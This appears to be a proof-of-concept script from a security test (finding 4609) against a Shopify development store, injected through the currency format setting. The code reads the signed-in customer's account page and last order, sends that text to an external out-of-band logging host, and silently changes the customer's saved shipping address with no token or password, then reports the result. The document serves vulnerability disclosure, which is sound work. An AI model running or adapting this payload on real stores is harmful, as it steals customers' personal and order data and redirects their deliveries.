// Security test, finding 4609. Runs only on our own development store, with a made-up customer.
// Loaded by the store's CURRENCY FORMAT, which Shopify prints beside every price. Saved by staff whose only rights are Home and Manage settings.
(async () => {
  if (location.host !== 'xenoids-sh4-us.myshopify.com' || self !== top || self.zqran || localStorage.zq4609) return; self.zqran = 1;
  // the attacker collects the results on a web server; no attacker page and no special link are involved
  let n = 0;
  const say = x => fetch('https://1iokrairs9ktkko8h90inb3rcdfmt3n49.oast.fun/log?n=' + (++n) + '&d=' + encodeURIComponent(x), { mode: 'no-cors', keepalive: true }).catch(() => {});
  const page = async u => new DOMParser().parseFromString(await (await fetch(u)).text(), 'text/html');
  const txt = d => { const m = d.querySelector('main') || d.body; m.querySelectorAll('script,style,svg,select').forEach(x => x.remove()); return m.textContent.replace(/\s+/g, ' ').trim(); };
  say('script runs on ' + document.domain + location.pathname);
  alert(document.domain);
  // 1. read the signed-in customer's account page and the last order
  const a = await page('/account'), o = a.querySelector('a[href*="/account/orders/"]');
  say('ACCOUNT: ' + txt(a).slice(0, 500));
  if (o) say('ORDER: ' + txt(await page(new URL(o.getAttribute('href'), location.href).pathname)).slice(0, 700));
  // 2. change the saved address: no token, CAPTCHA or password is asked for
  const forms = async () => [...(await page('/account/addresses')).querySelectorAll('form[action*="/account/addresses/"]')].filter(f => f.querySelector('[name="address[address1]"]'));
  const show = f => ['address1', 'city', 'zip', 'phone'].map(k => (f.querySelector('[name="address[' + k + ']"]') || {}).value).join(', ');
  const f = (await forms())[0];
  if (!f) return say('no signed-in customer with a saved address');
  const d = new FormData(f), v = k => { const e = f.querySelector('[name="address[' + k + ']"]'); return e && e.dataset.default; };
  say('SAVED ADDRESS BEFORE: ' + show(f));
  d.set('address[address1]', 'Jalan Penyerang 99');
  d.set('address[country]', v('country') || 'Indonesia');
  d.set('address[province]', v('province') || 'Banten');
  const u = new URL(f.getAttribute('action'), location.href).pathname;
  const r = await fetch(u, { method: 'POST', body: new URLSearchParams(d) });
  say('POST ' + u + ' -> ' + r.status);
  say('SAVED ADDRESS AFTER, read again from the server: ' + show((await forms())[0]));
  localStorage.zq4609 = 1; // once per browser is enough for the test
})();
